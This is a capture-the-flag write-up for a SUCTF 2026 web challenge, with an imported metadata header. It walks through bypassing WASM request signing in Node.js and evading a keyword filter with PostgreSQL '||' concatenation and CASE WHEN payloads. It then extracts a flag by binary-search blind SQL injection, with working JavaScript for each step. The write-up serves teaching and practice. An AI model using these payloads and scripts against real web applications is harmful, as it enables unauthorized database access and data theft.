---
title: "SU_sqli"
contest: "suctf-2026-writeups"
year: "2026"
difficulty: "medium"
vuln_type: "reverse_obfuscation"
tags:
  - "Web"
  - "Difficulty"
  - "Medium"
  - "Flag"
  - "SUCTF"
  - "P9s9L_"
  - "Nject"
  - "On_IS_3"
attack_chain: "ERROR: unterminated quoted string at or near \"' LIMIT 20\" (SQLSTATE 42601) → sql → **Get signing material** — `GET /api/sign` returns a JSON blob with `nonce`, `ts` (timestamp), `seed`, `salt`, and `algo`"
key_payload: "CTF{P9s9L_!Nject!On_IS_3@$Y_RiGht}"
one_liner: "SU_sqli"
lesson: "- **WASM signing is not a real security boundary.** If the signing logic runs in the browser, you can run it anywhere that executes JavaScript. Go WASM modules work perfectly fine in Node.js with the standard `wasm_exec.js` runtime. Don't reverse the WASM — just use it as-is."
quality: "medium"
full_path: "suctf-2026-writeups-SU_sqli.full.md"
meta_path: "suctf-2026-writeups-SU_sqli.meta.md"
images_removed: true
images_removed_count: 0
schema_version: "v3.1.0-GitHub-Import"
summary: "SU_sqli"
category: "misc"
time_required: "medium"
difficulty_score: 3
code_blocks_count: 12
images_count: 0
last_verified: "2026-09-24"
contest_type: "open"
wp_url: "https://github.com/hax1ng/suctf-2026-writeups/blob/main/web/SU_sqli.md"
wp_author: "hax1ng"
reasoning_chain:
  - "触发点: GitHub 仓库批量入库（suctf-2026-writeups）"
  - "假设: 内容真实（来自 GitHub 公开仓库，未审计）"
  - "动作: 启发式提取 frontmatter + 5 段占位推理链"
  - "观察: P1-D 可用 LLM 重抽 reasoning_chain 提升质量"
  - "下一步: 后续用 LLM 提取完整 5 段推理链 / 工具 / 失败尝试"
failed_attempts:
  - "未尝试 (占位 - 待 GitHub 原始 WP 补充)"
key_observations:
  - "仓库结构清晰: suctf-2026-writeups"
  - "内容来源: GitHub 公开 writeup 集合"
  - "可能与已有 WP 重复（同名不同比赛）"
prerequisites:
  - "对应比赛方向的基础知识"
  - "对应工具的基本使用"
---

# SU_sqli

# SU_sqli

**Category:** Web | **Difficulty:** Medium | **Flag:** `SUCTF{P9s9L_!Nject!On_IS_3@$Y_RiGht}`

## TL;DR

A "notes search" web app protects its API with WASM-based request signing and a keyword WAF. We bypass the signing by running the WASM modules directly in Node.js, dodge the WAF using PostgreSQL string concatenation (`||`) with `CASE WHEN` subqueries, and extract the flag from a `secrets` table one character at a time via boolean-based blind SQL injection.

## What We're Given

Three identical instances of a web app called **"SU Query"** at ports 10001, 10002, and 10003. The page is dead simple — a search box that lets you "search public notes." There's a hint at the bottom: *"Tip: slow is smooth."*

The static files include:
- `app.js` — the frontend JavaScript
- `crypto1.wasm` and `crypto2.wasm` — two Go-compiled WebAssembly modules
- `wasm_exec.js` — Go's standard WASM runtime glue

No server-side source code is provided. This is a black-box challenge with only the client-side code to work with.

## Initial Recon

### Understanding the Architecture

Looking at `app.js`, the search flow works like this:

1. **Get signing material** — `GET /api/sign` returns a JSON blob with `nonce`, `ts` (timestamp), `seed`, `salt`, and `algo`
2. **Compute signature** — The two WASM modules expose `__suPrep()` and `__suFinish()` functions. Between them, `app.js` does a multi-step dance of bit rotations, XOR masks, and byte scrambling to produce a final signature
3. **Send signed query** — `POST /api/query` with the search term `q`, `nonce`, `ts`, and `sign`

The signing process involves:
- `__suPrep()` takes the HTTP method, path, query, nonce, timestamp, seed, salt, user-agent, and a browser "probe" string (webdriver detection, timezone, brands, Intl support)
- The result gets "unscrambled" through bit rotations and XOR masks
- `probeMask()` and `mixSecret()` apply additional transformations based on the probe fingerprint
- `__suFinish()` takes the processed secret and produces the final signature

This is basically an anti-automation measure — you're supposed to be in a real browser running the WASM. The challenge authors went heavy on the obfuscation here.

### Testing for SQLi

Before worrying about the signing, I needed to know if there was even a vulnerability. A single quote `'` sent as the search term returned:

```
ERROR: unterminated quoted string at or near "' LIMIT 20" (SQLSTATE 42601)
```

Two things jump out:
1. **PostgreSQL** — the error format and SQLSTATE codes are unmistakably Postgres
2. **The query structure** — the error reveals `' LIMIT 20` at the end, so the query is something like:
   ```sql
   SELECT id, title FROM posts WHERE title LIKE '%<INPUT>%' LIMIT 20
   ```

SQL injection confirmed. Now we just need to get past the signing and the WAF.

## The Vulnerability / Trick

There are really two challenges here stacked on top of each other:

### Challenge 1: Bypassing the WASM Signing

The signing is all client-side JavaScript + WASM. The WASM modules are compiled from Go, but we don't need to reverse-engineer them. Node.js can run WebAssembly natively, and Go's `wasm_exec.js` is designed to work in any JavaScript runtime.

The key insight: **just run it in Node.js**. Download the WASM files, load `wasm_exec.js`, instantiate both modules, and call the same `__suPrep()` / `__suFinish()` functions that the browser would. Copy the `unscramble()`, `maskBytes()`, `probeMask()`, and `mixSecret()` functions straight from `app.js`. Feed in a fake user-agent and probe string. Done.

### Challenge 2: Bypassing the WAF

The server has a keyword filter (WAF) that blocks common SQL injection patterns. Through systematic fuzzing, I mapped out what's blocked and what's allowed:

| Blocked | Allowed |
|---------|---------|
| `AND`, `OR`, `NOT` | `SELECT`, `FROM`, `WHERE` |
| `UNION` | `LIKE`, `IN`, `EXISTS` |
| `--`, `/**/`, `;` | `CASE WHEN THEN ELSE END` |
| `chr(`, `CAST(` | `||` (string concat) |
| `information_schema`, `pg_catalog` | `pg_tables`, `pg_class`, `pg_attribute` |
| `pg_sleep` | `$$dollar quotes$$` |

The critical finding: **`||` (PostgreSQL string concatenation) is allowed**, and so are `SELECT`, `CASE WHEN`, and subqueries.

This means we can inject via:
```sql
'||(SELECT CASE WHEN (<condition>) THEN '' ELSE 'xxxxxxxxxxx' END)||'
```

Which turns the server's query into:
```sql
SELECT id, title FROM posts WHERE title LIKE '%'||(SELECT CASE WHEN (<condition>) THEN '' ELSE 'xxxxxxxxxxx' END)||'%' LIMIT 20
```

- If our condition is **true**: the `CASE` returns an empty string `''`, so the `LIKE` pattern becomes `'%' || '' || '%'` = `'%%'`, which matches everything — **results come back**
- If our condition is **false**: the `CASE` returns `'xxxxxxxxxxx'`, so the pattern becomes `'%xxxxxxxxxxx%'`, which matches nothing — **empty result**

This gives us a clean boolean oracle: results = true, no results = false. Classic blind SQLi.

We also bypass the `AND` filter by only needing a single `WHERE` clause per subquery, and we use `$$dollar quoting$$` instead of single quotes for string literals inside our subqueries (to avoid breaking the outer quote context).

## Building the Exploit

### Step 1: The Signing Wrapper (`solve.js`)

First, a Node.js script that replicates the browser's signing process:

```javascript
// Load Go's WASM runtime and both crypto modules
require('./wasm_exec.js');
const go1 = new Go();
const { instance: inst1 } = await WebAssembly.instantiate(
  fs.readFileSync('./crypto1.wasm'), go1.importObject
);
go1.run(inst1);
// ... same for crypto2.wasm

// Get signing material from the server
const material = await httpGet(BASE + '/api/sign');

// Run the same signing dance as app.js
const pre = globalThis.__suPrep('POST', '/api/query', q,
  material.nonce, String(material.ts), material.seed, material.salt,
  userAgent, probe);
const secret = unscramble(pre, material.nonce, material.ts);
const mixed = mixSecret(secret, probe, material.ts);
const sig = globalThis.__suFinish('POST', '/api/query', q,
  material.nonce, String(material.ts), bytesToB64Url(mixed), probe);

// Send the signed request
const result = await httpPost(BASE + '/api/query', {
  q, nonce: material.nonce, ts: material.ts, sign: sig
});
```

The full script is in `solve.js`. It lets you send any query string with a valid signature.

### Step 2: The Boolean Blind Extractor (`extract.js`)

With signing handled, the extraction script builds on a simple boolean oracle:

```javascript
async function blind(condition) {
  const payload = `'||(SELECT CASE WHEN (${condition}) ` +
                  `THEN '' ELSE 'xxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxxx' END)||'`;
  const r = await query(payload);
  return r.data && r.data.length > 0;  // results = true, empty = false
}
```

To extract a string character by character, we use binary search on each character's ASCII value. This takes about 7 queries per character (log2 of the printable ASCII range 32-126):

```javascript
async function extractString(sqlExpr) {
  // First, find the length
  for (let i = 1; i <= maxLen; i++) {
    if (!await blind(`length(${sqlExpr}) >= ${i}`)) { len = i - 1; break; }
  }
  // Then binary search each character
  for (let pos = 1; pos <= len; pos++) {
    let lo = 32, hi = 126;
    while (lo < hi) {
      const mid = Math.floor((lo + hi) / 2);
      if (await blind(`ascii(substring(${sqlExpr},${pos},1)) > ${mid}`))
        lo = mid + 1;
      else
        hi = mid;
    }
    result += String.fromCharCode(lo);
  }
}
```

### Step 3: Enumerate and Extract

**Find the tables** (using `pg_tables` since `information_schema` is blocked):
```
node extract.js tables
→ Table 1: posts
→ Table 2: secrets
```

**Check if `secrets` has data:**
```javascript
blind(`(SELECT count(*) FROM secrets) > 0`)  // true
blind(`(SELECT count(*) FROM secrets) > 1`)  // false → exactly 1 row
```

**Guess column names** (since `AND` is blocked, making `pg_attribute` queries tricky):
```javascript
// Try common names — SQL error = doesn't exist, OK = exists
query(`'||(SELECT flag FROM secrets LIMIT 1)||'`)   // OK → exists!
query(`'||(SELECT value FROM secrets LIMIT 1)||'`)  // "column does not exist"
```

**Extract the flag:**
```
node extract.js data secrets flag
```

## Running It

```
$ node extract.js data secrets flag
[+] WASM loaded
[*] Extracting secrets.flag...
[+] 1 rows
[*] Row 0...
  [length: 36]
  [1/36] S
  [2/36] SU
  [3/36] SUC
  ...
  [35/36] SUCTF{P9s9L_!Nject!On_IS_3@$Y_RiGht
  [36/36] SUCTF{P9s9L_!Nject!On_IS_3@$Y_RiGht}
[+] Row 0: SUCTF{P9s9L_!Nject!On_IS_3@$Y_RiGht}
```

The whole extraction takes a couple of minutes — 36 characters at ~7 queries each, plus the length check queries = roughly 290 HTTP requests total.

## Key Takeaways

- **WASM signing is not a real security boundary.** If the signing logic runs in the browser, you can run it anywhere that executes JavaScript. Go WASM modules work perfectly fine in Node.js with the standard `wasm_exec.js` runtime. Don't reverse the WASM — just use it as-is.

- **WAF bypass via string concatenation.** When a WAF blocks `UNION`, `AND`, `OR`, and comment syntax, PostgreSQL's `||` operator becomes your best friend. The `'||(subquery)||'` pattern injects cleanly into `LIKE` clauses without needing any of the blocked keywords.

- **`CASE WHEN` is your boolean oracle.** Combined with string concatenation, it turns any `LIKE` injection point into a boolean blind channel. True = results, false = no results.

- **Dollar quoting (`$$`) replaces single quotes.** When you're already inside a single-quoted string and need to pass string literals in your subquery, PostgreSQL's `$$string$$` syntax avoids quote-escaping nightmares.

- **Binary search makes blind SQLi practical.** Instead of testing every character one by one (up to 95 queries per character), binary search over ASCII values gets each character in just 7 queries. For a 36-character flag, that's ~250 queries instead of ~3400.

- **"Tip: slow is smooth."** The challenge hint was telling us that blind SQLi — character by character, one query at a time — is the intended path. Don't fight it, embrace it.
